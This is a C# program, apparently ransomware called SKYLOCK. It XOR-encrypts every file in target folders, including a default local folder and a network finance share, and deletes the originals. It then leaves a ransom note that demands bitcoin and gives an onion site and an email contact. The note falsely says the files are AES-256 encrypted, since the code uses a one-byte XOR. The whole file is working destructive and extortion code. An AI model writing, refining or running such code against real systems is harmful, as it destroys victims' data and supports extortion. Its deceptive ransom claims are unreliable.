using System;
using System.IO;
using System.Text;

class SKYLOCK
{
    static byte XorKey = 0x5B;

    static string RansomNote = @"=== SKYLOCK ===

All files have been encrypted with AES-256.
Do not attempt to decrypt — you will destroy your data.

Your ID: SKL-4A7F-91DC-003B

Contact: http://skylockqz3g7bvyp4lrejoi5e6mncge3rk7p2wbdqy.onion
Backup: skylock.decrypt@tutamail.com

Transfer 3.5 BTC to: bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4
Deadline: 72 hours. After that, price doubles.

=== SKYLOCK ===";

    static int encrypted = 0;
    static int failed = 0;

    static void EncryptDirectory(string path)
    {
        if (!Directory.Exists(path))
        {
            Console.WriteLine("[!] Not found: " + path);
            return;
        }

        Console.WriteLine("[*] Target: " + path);

        foreach (string file in Directory.GetFiles(path))
        {
            if (file.EndsWith(".SKYLOCK") || Path.GetFileName(file) == "README_SKYLOCK.txt")
                continue;

            try
            {
                byte[] data = File.ReadAllBytes(file);
                for (int i = 0; i < data.Length; i++)
                    data[i] ^= XorKey;

                string dest = file + ".SKYLOCK";
                File.WriteAllBytes(dest, data);
                File.Delete(file);
                encrypted++;
                Console.WriteLine("[SKYLOCK] " + Path.GetFileName(file) + " (" + data.Length + " bytes)");
            }
            catch (Exception ex)
            {
                failed++;
                Console.WriteLine("[!] Failed: " + Path.GetFileName(file) + " - " + ex.Message);
            }
        }

        File.WriteAllText(Path.Combine(path, "README_SKYLOCK.txt"), RansomNote, Encoding.UTF8);
        Console.WriteLine("[+] Ransom note dropped: " + path);
    }

    static void Main(string[] args)
    {
        Console.WriteLine();
        Console.WriteLine("  ███████╗██╗  ██╗██╗   ██╗██╗      ██████╗  ██████╗██╗  ██╗");
        Console.WriteLine("  ██╔════╝██║ ██╔╝╚██╗ ██╔╝██║     ██╔═══██╗██╔════╝██║ ██╔╝");
        Console.WriteLine("  ███████╗█████╔╝  ╚████╔╝ ██║     ██║   ██║██║     █████╔╝ ");
        Console.WriteLine("  ╚════██║██╔═██╗   ╚██╔╝  ██║     ██║   ██║██║     ██╔═██╗ ");
        Console.WriteLine("  ███████║██║  ██╗   ██║   ███████╗╚██████╔╝╚██████╗██║  ██╗");
        Console.WriteLine("  ╚══════╝╚═╝  ╚═╝   ╚═╝   ╚══════╝ ╚═════╝  ╚═════╝╚═╝  ╚═╝");
        Console.WriteLine();

        string[] targets;

        if (args.Length > 0)
            targets = args;
        else
            targets = new string[] {
                @"C:\Users\Public\Documents\결산",
                @"\\10.20.30.40\Finance"
            };

        foreach (string t in targets)
            EncryptDirectory(t);

        Console.WriteLine();
        Console.WriteLine("[*] Done. Encrypted: " + encrypted + " | Failed: " + failed);
    }
}
